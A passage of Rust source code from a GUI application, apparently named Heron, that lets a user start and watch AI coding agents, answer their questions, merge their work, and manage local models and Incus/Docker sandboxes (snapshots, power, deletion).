                let next = match current.and_then(|id| ids.iter().position(|candidate| candidate == id)) {
                    Some(at) => ids.get((at + 1) % ids.len()),
                    None => ids.first(),
                };
                match next {
                    Some(id) => self.update(Message::Open(Open::Thing(id.clone()))),
                    None => Task::none(),
                }
            }
            // No question first: unloading loses nothing, and the next request loads the model again.
            Message::Unload { item, model } => {
                self.outcome = Some((item.clone(), format!("Unloading {model}…")));
                let unloader = self.unloader;
                Task::perform(
                    background(move || match unloader(&model) {
                        Ok(()) => Ok(format!(
                            "{model} is unloaded and its memory is free. The next request to it loads it again."
                        )),
                        Err(error) => Err(format!("{model} could not be unloaded: {error:#}")),
                    }),
                    move |result| Message::Done(item, result),
                )
            }
            // No question either: the model is the same after it, only where it lies is not.
            Message::Reload {
                item,
                model,
                context,
                unloads_at,
            } => {
                self.outcome = Some((item.clone(), format!("Loading {model} again…")));
                let (unloader, loader) = (self.unloader, self.loader);
                // Kept as long as it had left, and a minute at the least.
                let keep = unloads_at.map(|at| at.saturating_sub(self.now_secs()).max(60));
                Task::perform(
                    background(move || reload(unloader, loader, &model, context, keep)),
                    move |result| Message::Done(item, result),
                )
            }
            Message::Accept {
                runtime,
                model,
                percent,
            } => {
                // It is accepted either way; only the next start would not know.
                if let Err(error) = self.accepted.accept(&runtime, &model, percent) {
                    eprintln!("heron: could not remember that {model} is accepted: {error}");
                }
                self.publish_status();
                Task::none()
            }
            Message::WarnAgain { runtime, model } => {
                if let Err(error) = self.accepted.warn_again(&runtime, &model) {
                    eprintln!("heron: could not remember to warn of {model} again: {error}");
                }
                self.publish_status();
                Task::none()
            }
            Message::Watch(Update::Sight(sight)) => {
                let first = self.sight.is_none();
                if self.sight.as_ref().is_none_or(|seen| seen.busy != sight.busy) {
                    self.waves.clear();
                }
                if let Some(item) = self.open_thing()
                    && !sight.items.iter().any(|new| new.id == item.id)
                {
                    self.vanished = Some((item.id.clone(), item.name.clone()));
                }
                self.sight = Some(sight);
                self.keep_questions();
                // Opened from the command line by name: its tab is known only now.
                if first && let Some(Open::Thing(key)) = self.open.clone() {
                    self.show_tab_of(&key);
                }
                if self.starting.as_deref().is_some_and(|id| self.find(id).is_some()) {
                    self.starting = None;
                }
                let live_keys: HashSet<(u32, u64)> = self
                    .things()
                    .iter()
                    .filter_map(|item| tell_view::agent(item).map(|agent| tell_view::typing_key(&agent)))
                    .collect();
                self.tern_typing.retain(|key, _| live_keys.contains(key));
                self.tern_typing_pending.retain(|key| live_keys.contains(key));
                let live_panes: Vec<u64> = self
                    .things()
                    .iter()
                    .filter_map(|item| match item.detail {
                        Detail::Agent { pane: Some(pane), .. } => Some(pane),
                        _ => None,
                    })
                    .collect();
                self.wall_feed.prune(&live_panes);
                let live_sessions: HashSet<String> = self
                    .things()
                    .iter()
                    .filter_map(|item| match &item.detail {
                        Detail::Agent {
                            session_file: Some(file),
                            ..
                        } => Some(file.clone()),
                        _ => None,
                    })
                    .collect();
                self.session_peeks_in_flight.retain(|file| live_sessions.contains(file));
                let open_session = self.open_thing().and_then(|item| match &item.detail {
                    Detail::Agent {
                        session_file: Some(file),
                        ..
                    } => Some(file.clone()),
                    _ => None,
                });
                self.seen.retain(|want, _| match want {
                    Want::Session { session_file } => {
                        live_sessions.contains(session_file) || open_session.as_deref() == Some(session_file.as_str())
                    }
                    _ => true,
                });
                self.publish_status();
                if self.open == Some(Open::Studio) {
                    self.sync_studio();
                }
                let history = self.history_sees();
                // The new-task view opened before the first look lists its copies now.
                let orphans = match first && self.open == Some(Open::NewTask) {
                    true => self.sweep_orphans(),
                    false => Task::none(),
                };
                let typing = self.refresh_tern_typing();
                let peeks = self.peek_wall_sessions();
                let capture = self.maybe_capture_wall_pane();
                Task::batch([self.tell(), history, orphans, typing, peeks, capture])
            }
            Message::Watch(Update::Log(entries)) => {
                self.history.absorb(entries);
                Task::none()
            }
            Message::View((Want::Screen { project, name }, Seen::Screen(png))) => {
                let matches_open = self.open_thing().is_some_and(|item| {
                    item.running
                        && item.isolation == Isolation::Vm
                        && matches!(&item.detail, Detail::Incus { project: p, .. } if p == &project && item.name == name)
                });
                if matches_open {
                    self.screen = Some(((project, name), image::Handle::from_bytes(png)));
                }
                Task::none()
            }
            Message::View((want, seen)) => {
                let changed = matches!(want, Want::Changed { .. });
                let is_session = matches!(want, Want::Session { .. });
                if let Want::Session { session_file } = &want {
                    self.session_peeks_in_flight.remove(session_file);
                }
                self.seen.insert(want, seen);
                if changed {
                    self.pin_shown_file();
                }
                if is_session && self.open == Some(Open::Studio) {
                    self.sync_studio();
                }
                Task::none()
            }
            Message::Tick => {
                if self.day_night.is_window_clock_sync() {
                    self.now = SystemTime::now();
                    self.apply_day_night();
                }
                Task::none()
            }
            Message::Inspect(gauge) => {
                // What it showed the last time it was open is old news.
                self.seen.remove(&Want::Holders(gauge));
                self.inspecting = Some(gauge);
                Task::none()
            }
            Message::Uninspect => {
                if let Some(gauge) = self.inspecting.take() {
                    self.seen.remove(&Want::Holders(gauge));
                    Task::none()
                } else if self.open == Some(Open::Studio) && self.studio.locked.is_some() {
                    // In Studio, Escape first lets the camera go of the desk it is kept on.
                    self.studio_act(studio::Act::Unlock);
                    Task::none()
                } else if matches!(
                    self.open,
                    Some(Open::Studio | Open::Settings | Open::Thing(_) | Open::NewTask)
                ) {
                    self.open = None;
                    self.leave_view();
                    Task::batch([self.peek_wall_sessions(), self.maybe_capture_wall_pane()])
                } else {
                    Task::none()
                }
            }
            Message::Span(span) => {
                self.span = span;
                self.read_spread()
            }
            Message::Spread(span, spread) => {
                // What was read for a span no longer picked is old news.
                if span == self.span {
                    self.spread = Some((span, spread));
                    self.busy_over.clear();
                    self.full_over.clear();
                }
                Task::none()
            }
            // A minute is over: a longer span shows it.
            Message::Watch(Update::Recorded) => self.read_spread(),
            Message::Visit(link) => {
                if prose::is_safe_web_url(&link) {
                    (self.visitor)(link);
                }
                Task::none()
            }
            Message::Blink => {
                self.blink = self.blink.wrapping_add(1);
                Task::none()
            }
            Message::Fold(key) => {
                if let Err(error) = self.folds.toggle(&key) {
                    eprintln!("heron: could not remember the fold: {error}");
                }
                Task::none()
            }
            Message::Limit(limit, typed) => {
                self.typed_limits.insert(limit, typed);
                self.changing = None;
                self.changed = None;
                Task::none()
            }
            Message::Change => {
                let asked = self.open_thing().map(|item| (item.id.clone(), self.edit_of(item)));
                match asked {
                    Some((item, Ok(Some(edit)))) => self.changing = Some((item, edit)),
                    Some((item, Ok(None))) => self.changed = Some((item, "Nothing was changed.".to_owned())),
                    Some((item, Err(problem))) => self.changed = Some((item, problem)),
                    None => {}
                }
                Task::none()
            }
            // What was typed stays until the change is made, so that one Incus or Docker refuses
            // can be put right.
            Message::ChangeNow => match self.changing.take() {
                Some((item, edit)) => Task::perform(
                    background(move || change::apply(&edit).map_err(|error| format!("{error:#}"))),
                    move |result| Message::Changed(item, result),
                ),
                None => Task::none(),
            },
            Message::Changed(item, result) => {
                // Once made, the time left typed in goes: it would stay while the real one runs
                // down, and go out again with the next change. The other fields keep what was
                // typed, which is what the thing has now, or was typed while it was changed.
                if result.is_ok() && self.open_thing().is_some_and(|open| open.id == item) {
                    self.typed_limits.remove(&Limit::Minutes);
                }
                self.changed = Some((item, result.unwrap_or_else(|problem| problem)));
                lookout::look_again();
                Task::none()
            }
            Message::Shell(item) => {
                let machine = self.find(&item).and_then(|thing| match &thing.detail {
                    Detail::Incus { project, .. } => Some((project.clone(), thing.name.clone())),
                    _ => None,
                });
                match machine {
                    Some((project, name)) => {
                        let opener = self.shell_opener;
                        Task::perform(
                            background(move || opener(&project, &name).map_err(|error| format!("{error:#}"))),
                            move |result| Message::Done(item, result),
                        )
                    }
                    None => Task::none(),
                }
            }
            Message::SnapshotName(name) => {
                self.snapshot_name = name;
                // While a snapshot is being dealt with, its words stay: they are the only sign.
                if !self
                    .open_thing()
                    .is_some_and(|item| self.snapshot_busy.contains(&item.id))
                {
                    self.snapshotted = None;
                }
                Task::none()
            }
            // Taking a snapshot loses nothing, so it is not asked about.
            Message::Snapshot(change::Snapshot::Take(name)) => {
                let name = name.trim().to_owned();
                let item = self.open_thing().map(|item| item.id.clone());
                match (item, heron_core::incus::check_snapshot_name(&name)) {
                    (Some(item), Ok(())) => self.snapshot_now(item, change::Snapshot::Take(name)),
                    (Some(item), Err(_)) => {
                        self.snapshotted = Some((item, SNAPSHOT_NAMES.to_owned()));
                        Task::none()
                    }
                    (None, _) => Task::none(),
                }
            }
            Message::Snapshot(deed) => {
                self.snapshotting = self.open_thing().map(|item| (item.id.clone(), deed));
                Task::none()
            }
            Message::SnapshotNow => match self.snapshotting.take() {
                Some((item, deed)) => self.snapshot_now(item, deed),
                None => Task::none(),
            },
            Message::Snapshotted(item, deed, result) => {
                self.snapshot_busy.remove(&item);
                // Once it is taken, its name goes from the field, unless another was typed since.
                if let (Ok(_), change::Snapshot::Take(taken)) = (&result, &deed)
                    && self.open_thing().is_some_and(|open| open.id == item)
                    && self.snapshot_name.trim() == taken
                {
                    self.snapshot_name.clear();
                }
                self.snapshotted = Some((item, result.unwrap_or_else(|problem| problem)));
                lookout::look_again();
                Task::none()
            }
            // Stopping ends what runs in it, so it is asked about; the others lose nothing.
            Message::Power(change::Power::Stop) => {
                self.stopping = self.open_thing().map(|item| item.id.clone());
                Task::none()
            }
            Message::Power(power) => match self.open_thing().map(|item| item.id.clone()) {
                Some(item) => self.power_now(item, power),
                None => Task::none(),
            },
            Message::StopNow => match self.stopping.take() {
                Some(item) => self.power_now(item, change::Power::Stop),
                None => Task::none(),
            },
            Message::Powered(item, result) => {
                self.power_busy.remove(&item);
                self.outcome = Some((item, result.unwrap_or_else(|problem| problem)));
                lookout::look_again();
                Task::none()
            }
            // What was read of the folder before goes: it is not shown again.
            Message::Browse(folder) => {
                self.seen
                    .retain(|want, _| !matches!(want, Want::Folder { .. } | Want::File { .. }));
                self.folder = Some(folder);
                self.file = None;
                self.copied = None;
                Task::none()
            }
            Message::Read(file) => {
                self.seen.retain(|want, _| !matches!(want, Want::File { .. }));
                self.file = file;
                self.copied = None;
                Task::none()
            }
            Message::CopyOut(path) => match self.open_thing().map(|item| (item.id.clone(), item.ending.clone())) {
                Some((item, Some(Ending::Sandbox { name }))) => {
                    self.copied = Some((item.clone(), "Copying…".to_owned()));
                    let copier = self.copier;
                    Task::perform(
                        background(move || copier(&name, &path).map_err(|error| format!("{error:#}"))),
                        move |result| Message::Copied(item, result),
                    )
                }
                _ => Task::none(),
            },
            Message::Copied(item, result) => {
                self.copied = Some((item, result.unwrap_or_else(|problem| problem)));
                Task::none()
            }
            Message::Open(open) if self.open.as_ref() != Some(&open) => {
                match &open {
                    Open::Thing(id) => {
                        self.unseen.remove(id);
                        self.show_tab_of(id);
                    }
                    Open::Changes(id) => self.changes_page.enter(id),
                    Open::NewTask | Open::History | Open::Studio | Open::Settings => {}
                }
                self.open = Some(open);
                if self.open == Some(Open::Studio) {
                    // Seat actors and populate Studio dialogue from any surviving `self.seen`
                    // session entries BEFORE `leave_view()` prunes `self.seen` to active wants.
                    self.sync_studio();
                    self.studio.opened();
                }
                self.leave_view();
                if matches!(self.open, Some(Open::Changes(_))) {
                    self.pin_shown_file();
                }
                match self.open {
                    Some(Open::NewTask) => {
                        let folders = self.load_folders();
                        let models = self.want_models(self.draft.harness);
                        // Only once the wall has been looked at: before, every copy is unknown.
                        let orphans = match self.sight.is_some() {
                            true => self.sweep_orphans(),
                            false => Task::none(),
                        };
                        let git = self.probe_git_facts();
                        Task::batch([folders, models, orphans, git])
                    }
                    Some(Open::History) => self.enter_history(),
                    Some(Open::Studio) => Task::none(),
                    Some(Open::Thing(_)) => self.refresh_tern_typing(),
                    _ => Task::none(),
                }
            }
            Message::Open(Open::Thing(id)) => {
                self.unseen.remove(&id);
                self.refresh_tern_typing()
            }
            Message::Open(_) => Task::none(),
            Message::Close => {
                self.open = None;
                self.leave_view();
                Task::batch([self.peek_wall_sessions(), self.maybe_capture_wall_pane()])
            }
            Message::Tab(tab) => {
                self.tab = tab;
                if tab == wall::Tab::Agents {
                    Task::batch([self.peek_wall_sessions(), self.maybe_capture_wall_pane()])
                } else {
                    Task::none()
                }
            }
            Message::Past(act) => self.history_act(act),
            Message::Studio(act) => {
                self.studio_act(act);
                Task::none()
            }
            Message::Answering(key, change) => {
                if let Some((_, Some(answers))) = self.forms.get_mut(&key) {
                    answers.apply(change);
                }
                Task::none()
            }
            Message::Writing(key, action) => {
                if let Some(content) = self.writings.get_mut(&key) {
                    content.perform(action);
                }
                Task::none()
            }
            Message::Answer { key, reply } => self.answer(key, reply),
            Message::Decline(key) => {
                // A check that runs now sends nothing after a no, even one that does not arrive.
                if let Some((_, Some(answers))) = self.forms.get_mut(&key) {
                    answers.stop_checking();
                }
                self.answer(key, Some(unanswered()))
            }
            Message::Checked { key, checked } => self.checked(key, checked),
            Message::Answered { key, item, result } => {
                if let Err(problem) = result {
                    self.sent.remove(&key);
                    self.outcome = Some((item, format!("The answer did not arrive: {problem}")));
                }
                lookout::look_again();
                Task::none()
            }
            Message::ShowInTern { item, pane } => {
                Task::perform(background(move || show_in_tern(pane)), move |result| {
                    Message::Done(item, result)
                })
            }
            Message::Folder(folder) => {
                self.draft.folder = folder;
                self.draft.problem = None;
                self.probe_git_facts()
            }
            Message::Folders(folders) => {
                self.draft.folders = folders;
                self.draft.folders_loading = false;
                Task::none()
            }
            Message::OwnCopy(on) => {
                self.draft.own_copy = on;
                Task::none()
            }
            Message::GitFacts(folder, facts) => {
                if self.draft.folder.trim() == folder {
                    self.draft.git_facts = Some((folder, facts));
                }
                Task::none()
            }
            Message::Orphans(orphans) => {
                self.draft.orphans = orphans;
                Task::none()
            }
            Message::Changes(act) => self.changes_act(act),
            Message::Finish { item, copy, how, task } => {
                self.finishing = Some((item, *copy, how, task));
                self.hooks_changed = None;
                self.conflict = None;
                Task::none()
            }
            Message::FinishNow => match self.finishing.take() {
                Some((item, copy, how, task)) => {
                    self.hooks_changed = None;
                    if self.find(&item).is_some_and(|thing| thing.running && thing.active) {
                        self.finished_note = Some((
                            item,
                            "It is at work right now: stop it first before finishing its copy.".to_owned(),
                        ));
                        return Task::none();
                    }
                    self.finished_note = Some((item.clone(), "Finishing…".to_owned()));
                    let finisher = self.finisher;
                    let keeper = self.keeper;
                    Task::perform(
                        background(move || finisher(&copy, how, &task, keeper).map_err(|e| format!("{e:#}"))),
                        move |result| Message::Finished(item, result),
                    )
                }
                None => Task::none(),
            },
            Message::LookAtHooks => {
                if let Some((.., looking)) = &mut self.hooks_changed {
                    *looking = true;
                }
                Task::none()
            }
            Message::Finished(item, result) => {
                match result {
                    Ok(copy::Outcome::Done(words)) => {
                        self.finished_note = Some((item, words));
                        self.conflict = None;
                        lookout::look_again();
                        return self.sweep_orphans();
                    }
                    Ok(copy::Outcome::HooksChanged {
                        changed,
                        copy,
                        how,
                        task,
                    }) => {
                        // Nothing was done: the question is asked again, with what changed.
                        self.finished_note = None;
                        self.hooks_changed = Some((item.clone(), changed, false));
                        self.finishing = Some((item, *copy, how, task));
                    }
                    Ok(copy::Outcome::Conflict { target, files }) => {
                        let worker_id = self.find(&item).and_then(|thing| match &thing.detail {
                            Detail::Agent { worker: Some(w), .. } => Some(w.id.clone()),
                            _ => None,
                        });
                        self.finished_note = Some((
                            item.clone(),
                            format!(
                                "Conflicts with {target} in {}. The merge was undone in the copy so your folder stayed clean.",
                                files.join(", ")
                            ),
                        ));
                        if let Some(worker_id) = worker_id {
                            self.conflict = Some((item, worker_id, target, files));
                        }
                    }
                    Err(problem) => {
                        self.finished_note = Some((item, problem));
                        // Looked at again at once: choosing again then acts on what is shown now.
                        lookout::look_again();
                        return self.sweep_orphans();
                    }
                }
                Task::none()
            }
            Message::AskMerge {
                item,
                worker_id,
                target,
                files,
            } => {
                self.conflict = None;
                let text = format!(
                    "Merge {target} into your branch, resolve the conflicts in {}, and commit.",
                    files.join(", ")
                );
                let keeper = self.keeper;
                self.finished_note = Some((item.clone(), format!("Asked it to merge {target}…")));
                Task::perform(
                    background(move || {
                        keeper(&worker_id, &Order::Say { text })
                            .map(|()| format!("Asked it to bring in {target}."))
                            .map_err(|e| format!("Could not ask it: {e:#}"))
                    }),
                    move |result| Message::Done(item, result),
                )
            }
            Message::Harness(harness) => {
                if self.draft.harness != harness {
                    self.draft.harness = harness;
                    self.draft.model = None;
                }
                self.want_models(harness)
            }
            Message::Model(model) => {
                self.draft.model = (model != DEFAULT_MODEL).then_some(model);
                Task::none()
            }
            Message::Models(harness, listed) => {
                let models = match listed {
                    Ok(models) => {
                        // A program that needs a model picked is not offered its own choice.
                        let own = (!harness.needs_model()).then(|| DEFAULT_MODEL.to_owned());
                        let all = own.into_iter().chain(models).map(ModelName).collect();
                        Models::Ready(combo_box::State::new(all))
                    }
                    Err(problem) => Models::Failed(problem),
                };
                self.models.insert(harness, models);
                Task::none()
            }
            Message::Task(action) => {
                self.draft.task.perform(action);
                self.draft.problem = None;
                Task::none()
            }
            Message::Start => self.start(),
            Message::Started(Ok((id, note))) => {
                self.draft = Draft::default();
                let key = format!("worker:{id}");
                self.starting = Some(key.clone());
                lookout::look_again();
                let open = self.update(Message::Open(Open::Thing(key.clone())));
                // Said in its view once it is open: opening a view forgets the words before.
                if let Some(note) = note {
                    self.outcome = Some((key, note));
                }
                return open;
            }
            Message::Started(Err(problem)) => {
                self.draft.sending = false;
                self.draft.problem = Some(problem);
                Task::none()
            }
            Message::Saying(id, text) => {
                self.sayings.insert(id, text);
                Task::none()
            }
            // The text leaves its field at once, so that a second Send does not send it again; it
            // comes back when it did not arrive, so that it need not be typed again. Not when it
            // went out and only the answer did not come: it may still arrive, and twice is worse.
            Message::Say(id) => match self.sayings.remove(&id) {
                Some(text) if !text.trim().is_empty() => {
                    let said = Order::Say { text: text.clone() };
                    let (worker, item, keeper) = (id.clone(), format!("worker:{id}"), self.keeper);
                    Task::perform(
                        background(move || {
                            keeper(&worker, &said).map_err(|error| match error.downcast_ref::<workers::Unanswered>() {
                                Some(_) => (true, format!("It may not have been told: {error:#}")),
                                None => (false, format!("It could not be told: {error:#}")),
                            })
                        }),
                        move |result| match result {
                            Ok(()) => Message::Done(item.clone(), Ok("Sent.".to_owned())),
                            Err((true, problem)) => Message::Done(item.clone(), Err(problem)),
                            Err((false, problem)) => Message::Unsaid {
                                id: id.clone(),
                                text: text.clone(),
                                problem,
                            },
                        },
                    )
                }
                _ => Task::none(),
            },
            Message::Unsaid { id, text, problem } => {
                // Before whatever was typed since.
                let back = match self.sayings.remove(&id).filter(|typed| !typed.trim().is_empty()) {
                    Some(typed) => format!("{text} {typed}"),
                    None => text,
                };
                self.sayings.insert(id.clone(), back);
                // The field's caret stays where it was in what was typed since, which is now
                // inside the text: what is typed next goes at the end.
                let caret = iced::widget::operation::move_cursor_to_end(saying_id(&id));
                let done = self.update(Message::Done(format!("worker:{id}"), Err(problem)));
                return Task::batch([caret, done]);
            }
            Message::Stop(id) => self.order(&id, Order::Stop, "Asked to stop."),
            // An agent that has ended only leaves its report: that goes without asking. A
            // machine that does not run is still asked about: deleting it loses what is in it.
            Message::End { item, ending }
                if matches!(ending, Ending::Worker { .. }) && self.find(&item).is_some_and(|thing| !thing.running) =>
            {
                self.end_now(item, ending)
            }
            Message::End { item, ending } => {
                self.ending = Some((item, ending));
                Task::none()
            }
            Message::EndNow => match self.ending.take() {
                Some((item, ending)) => self.end_now(item, ending),
                None => Task::none(),
            },
            Message::KeepIt => {
                self.ending = None;
                self.changing = None;
                self.snapshotting = None;
                self.stopping = None;
                self.finishing = None;
                self.hooks_changed = None;
                Task::none()
            }
            Message::Done(item, result) => {
                self.outcome = Some((item, result.unwrap_or_else(|problem| problem)));
                lookout::look_again();
                Task::none()
            }
            Message::RuleNote(key, note) => {
                self.rule_notes.insert(key, note);
                Task::none()
            }
            Message::RuleAnswer { key, choice } => self.answer_rule(key, choice),
            Message::Tell(item) => self.type_in_tern(item),
            Message::Untold { item, text, problem } => self.untyped(item, text, problem),
            Message::TernTyping(key, typing) => {
                self.tern_typing_pending.remove(&key);
                self.tern_typing.insert(key, typing);
                Task::none()
            }
        };
        self.now = SystemTime::now();
        self.keep_awake();
        task
    }

    /// Keeps what was filled in for each open question, reads the questions that are new,
    /// and lets go of those that are no longer asked.
    fn keep_questions(&mut self) {
        let asked: Vec<(String, Ask)> = self
            .things()
            .iter()
            .flat_map(|item| match &item.detail {
                Detail::Agent { asks, .. } | Detail::Incus { asks, .. } => {
                    asks.iter().map(|ask| (ask_key(item, ask), ask.clone())).collect()
                }
                _ => Vec::new(),
            })
            .collect();
        for (key, ask) in &asked {
            match &ask.prompt {
                Prompt::Form { html } if !self.forms.contains_key(key) => {
                    let form = Form::parse(html);
                    let answers = ask.id.is_some().then(|| Answers::new(&form));
                    self.forms.insert(key.clone(), (form, answers));
                }
                Prompt::Write { prefill, .. } if !self.writings.contains_key(key) => {
                    let prefill = look::typable(prefill.as_deref().unwrap_or_default(), true);
                    let content = text_editor::Content::with_text(&prefill);
                    self.writings.insert(key.clone(), content);
                }
                _ => {}
            }
        }
        let open: HashSet<&String> = asked.iter().map(|(key, _)| key).collect();
        self.forms.retain(|key, _| open.contains(key));
        self.writings.retain(|key, _| open.contains(key));
        self.sent.retain(|key| open.contains(key));
        self.rule_notes.retain(|key, _| open.contains(key));
    }

    /// Sends an agent Heron started the answer to one of its questions. The answers of a form
    /// that must match patterns are matched off the window's thread first, one check at a time.
    fn answer(&mut self, key: String, reply: Option<Map<String, Value>>) -> Task<Message> {
        let reply = match (reply, self.forms.get_mut(&key)) {
            (None, Some((form, Some(answers)))) => {
                if answers.checking() {
                    return Task::none();
                }
                match answers.reply(form) {
                    Submitted::Ready(data) => Some(form_reply(data)),
                    // A field that breaks a rule of the form says so under itself.
                    Submitted::Held => return Task::none(),
                    Submitted::Check(check) => {
                        return Task::perform(background(move || check.run()), move |checked| Message::Checked {
                            key,
                            checked,
                        });
                    }
                }
            }
            (reply, _) => reply,
        };
        let Some((item, worker, order)) = self.answer_order(&key, reply) else {
            return Task::none();
        };
        self.sent.insert(key.clone());
        let keeper = self.keeper;
        Task::perform(
            background(move || keeper(&worker, &order).map_err(|error| format!("{error:#}"))),
            move |result| Message::Answered { key, item, result },
        )
    }

    /// Sends a form's answers once they matched their patterns; else each that did not says why
    /// under itself.
    fn checked(&mut self, key: String, checked: form::Checked) -> Task<Message> {
        let data = match self.forms.get_mut(&key) {
            Some((_, Some(answers))) => answers.checked(checked),
            _ => None,
        };
        match data {
            Some(data) => self.answer(key, Some(form_reply(data))),
            None => Task::none(),
        }
    }

    /// The order that answers the question `key` with `reply`, or else with what has been written,
    /// and the item and the agent it goes to. `None` while there is nothing to send.
    fn answer_order(&mut self, key: &str, reply: Option<Map<String, Value>>) -> Option<(String, String, Order)> {
        let (item, ask) = self.question(key)?;
        let (
            Detail::Agent {
                worker: Some(worker), ..
            },
            Some(ask_id),
        ) = (&item.detail, ask.id.clone())
        else {
            return None;
        };
        let (item, worker, prompt) = (item.id.clone(), worker.id.clone(), ask.prompt.clone());
        let reply = match (reply, &prompt) {
            (Some(reply), _) => reply,
            (None, Prompt::Write { lines, .. }) => {
                let text = self
                    .writings
                    .get(key)
                    .map(text_editor::Content::text)
                    .unwrap_or_default();
                let text = if *lines { text } else { text.replace('\n', " ") };
                Map::from_iter([("value".to_owned(), Value::String(text.trim_end().to_owned()))])
            }
            // A pick, a yes or a no is sent by its own click; a form's answers by `answer`.
            (None, Prompt::Pick { .. } | Prompt::Confirm { .. } | Prompt::Rule { .. } | Prompt::Form { .. }) => {
                return None;
            }
        };
        Some((item, worker, Order::Answer { id: ask_id, reply }))
    }

    /// Gives an agent Heron started an order; `done` says how it went when it went well.
    fn order(&self, id: &str, order: Order, done: &'static str) -> Task<Message> {
        let (worker, item) = (id.to_owned(), format!("worker:{id}"));
        let keeper = self.keeper;
        Task::perform(
            background(move || {
                keeper(&worker, &order)
                    .map(|()| done.to_owned())
                    .map_err(|error| format!("It could not be told: {error:#}"))
            }),
            move |result| Message::Done(item, result),
        )
    }

    fn start(&mut self) -> Task<Message> {
        if self.draft.sending {
            return Task::none();
        }
        self.draft.sending = true;
        let folder = with_home(self.draft.folder.trim());
        let task = self.draft.task.text();
        let (harness, model) = (self.draft.harness, self.draft.model.clone());
        let own_copy = self.draft.own_copy;
        let starter = self.starter;
        Task::perform(
            background(move || {
                starter(&folder, &task, harness, model.as_deref(), own_copy).map_err(|e| format!("{e:#}"))
            }),
            Message::Started,
        )
    }

    fn probe_git_facts(&self) -> Task<Message> {
        let typed = self.draft.folder.trim().to_owned();
        if typed.is_empty() {
            return Task::none();
        }
        let expanded = with_home(&typed);
        Task::perform(
            background(move || copy::facts(std::path::Path::new(&expanded))),
            move |facts| Message::GitFacts(typed, facts),
        )
    }

    /// Finds the copies no agent works in, in the background: from what is on disk, since an
    /// agent's copy is made before its agent is on the wall.
    fn sweep_orphans(&self) -> Task<Message> {
        Task::perform(background(self.sweeper), Message::Orphans)
    }

    fn end_now(&mut self, item: String, ending: Ending) -> Task<Message> {
        // Until it says how it went: a container can take its whole stop time to end.
        if matches!(ending, Ending::Sandbox { .. } | Ending::Container { .. }) {
            self.outcome = Some((item.clone(), "Deleting…".to_owned()));
        }
        let ender = self.ender;
        Task::perform(
            background(move || ender(&ending).map_err(|error| format!("{error:#}"))),
            move |result| Message::Done(item, result),
        )
    }

    /// Does `deed` to a snapshot of the sandbox `item`, and says meanwhile that it is being done:
    /// a restore of a Windows sandbox takes about 20 seconds.
    fn snapshot_now(&mut self, item: String, deed: change::Snapshot) -> Task<Message> {
        let Some(Ending::Sandbox { name }) = self.find(&item).and_then(|thing| thing.ending.clone()) else {
            return Task::none();
        };
        if !self.snapshot_busy.insert(item.clone()) {
            return Task::none();
        }
        let doing = match &deed {
            change::Snapshot::Take(_) => "Taking the snapshot…",
            change::Snapshot::Restore(_) => "Restoring…",
            change::Snapshot::Delete(_) => "Deleting the snapshot…",
        };
        self.snapshotted = Some((item.clone(), doing.to_owned()));
        let (done, snapshotter) = (deed.clone(), self.snapshotter);
        Task::perform(
            background(move || snapshotter(&name, &deed).map_err(|error| format!("{error:#}"))),
            move |result| Message::Snapshotted(item, done, result),
        )
    }

    /// Does `power` to the sandbox `item`, and says meanwhile that it is being done: a Windows
    /// sandbox takes up to a minute to shut down.
    fn power_now(&mut self, item: String, power: change::Power) -> Task<Message> {
        let Some(Ending::Sandbox { name }) = self.find(&item).and_then(|thing| thing.ending.clone()) else {
            return Task::none();
        };
        if !self.power_busy.insert(item.clone()) {
            return Task::none();
        }
        let doing = match power {
            change::Power::Stop => "Stopping…",
            change::Power::Start => "Starting…",
            change::Power::Pause => "Pausing…",
            change::Power::Resume => "Resuming…",
        };
        self.outcome = Some((item.clone(), doing.to_owned()));
        let powerer = self.powerer;
        Task::perform(
            background(move || powerer(&name, power).map_err(|error| format!("{error:#}"))),
            move |result| Message::Powered(item, result),
        )
    }

    /// Forgets transient state that belonged to the previous view and prunes `self.seen` down to
    /// the `Want`s still watched by the current view (so surviving `view::watch` subscriptions
    /// across `Studio <-> Thing` or `Thing <-> Changes` never lose their cached `Seen` data).
    fn leave_view(&mut self) {
        self.screen = None;
        self.ending = None;
        self.changing = None;
        self.outcome = None;
        self.changed = None;
        self.typed_limits.clear();
        self.snapshot_name.clear();
        self.snapshotting = None;
        self.snapshotted = None;
        self.stopping = None;
        self.finishing = None;
        self.finished_note = None;
        self.conflict = None;
        self.folder = None;
        self.file = None;
        self.copied = None;
        self.vanished = None;
        let mut keep = self.active_wants();
        for want in self.wall_session_wants() {
            if !keep.contains(&want) {
                keep.push(want);
            }
        }
        if let Some(gauge) = self.inspecting {
            keep.push(Want::Holders(gauge));
        }
        self.seen.retain(|want, _| keep.contains(want));
    }

    /// True when the Monitor Wall's `Agents` tab is currently the visible surface (not covered by
    /// Studio, History, Settings, or full-screen Changes).
    fn on_agents_wall(&self) -> bool {
        self.tab == wall::Tab::Agents
            && !matches!(
                self.open,
                Some(Open::Studio | Open::History | Open::Settings | Open::Changes(_))
            )
    }

    /// Visible Tern pane candidates within the same top `wall_feed::VISIBLE_LIMIT` Agents-tab slice
    /// used by `wall_session_wants`, eliminating cap/ordering mismatches.
    fn wall_pane_targets(&self) -> Vec<crate::wall_feed::PaneTarget> {
        self.on_tab(wall::Tab::Agents)
            .take(crate::wall_feed::VISIBLE_LIMIT)
            .filter_map(|item| match item.detail {
                Detail::Agent { pane: Some(pane), .. } if item.running => Some(crate::wall_feed::PaneTarget {
                    pane,
                    active: item.active,
                    last_output: item.since,
                }),
                _ => None,
            })
            .collect()
    }

    /// Session wants for the visible agents on the Agents tab of the Monitor Wall.
    fn wall_session_wants(&self) -> Vec<Want> {
        self.on_tab(wall::Tab::Agents)
            .take(crate::wall_feed::VISIBLE_LIMIT)
            .filter_map(|item| match &item.detail {
                Detail::Agent {
                    session_file: Some(file),
                    ..
                } => Some(Want::Session {
                    session_file: file.clone(),
                }),
                _ => None,
            })
            .collect()
    }

    /// Dispatches a one-shot background read of `Want::Session` for each visible agent on the
    /// Agents wall whose session is not currently cached or in flight, so CRT monitors populate
    /// cleanly even when unfocused or after an agent shifts back into the visible slice.
    fn peek_wall_sessions(&mut self) -> Task<Message> {
        if !self.wall_session_peek {
            return Task::none();
        }
        let mut tasks = Vec::new();
        for want in self.wall_session_wants() {
            let Want::Session { session_file } = &want else {
                continue;
            };
            if self.seen.contains_key(&want) || !self.session_peeks_in_flight.insert(session_file.clone()) {
                continue;
            }
            let wanted = want.clone();
            tasks.push(Task::perform(
                background(move || {
                    let seen = wanted.look();
                    (wanted, seen)
                }),
                Message::View,
            ));
        }
        Task::batch(tasks)
    }

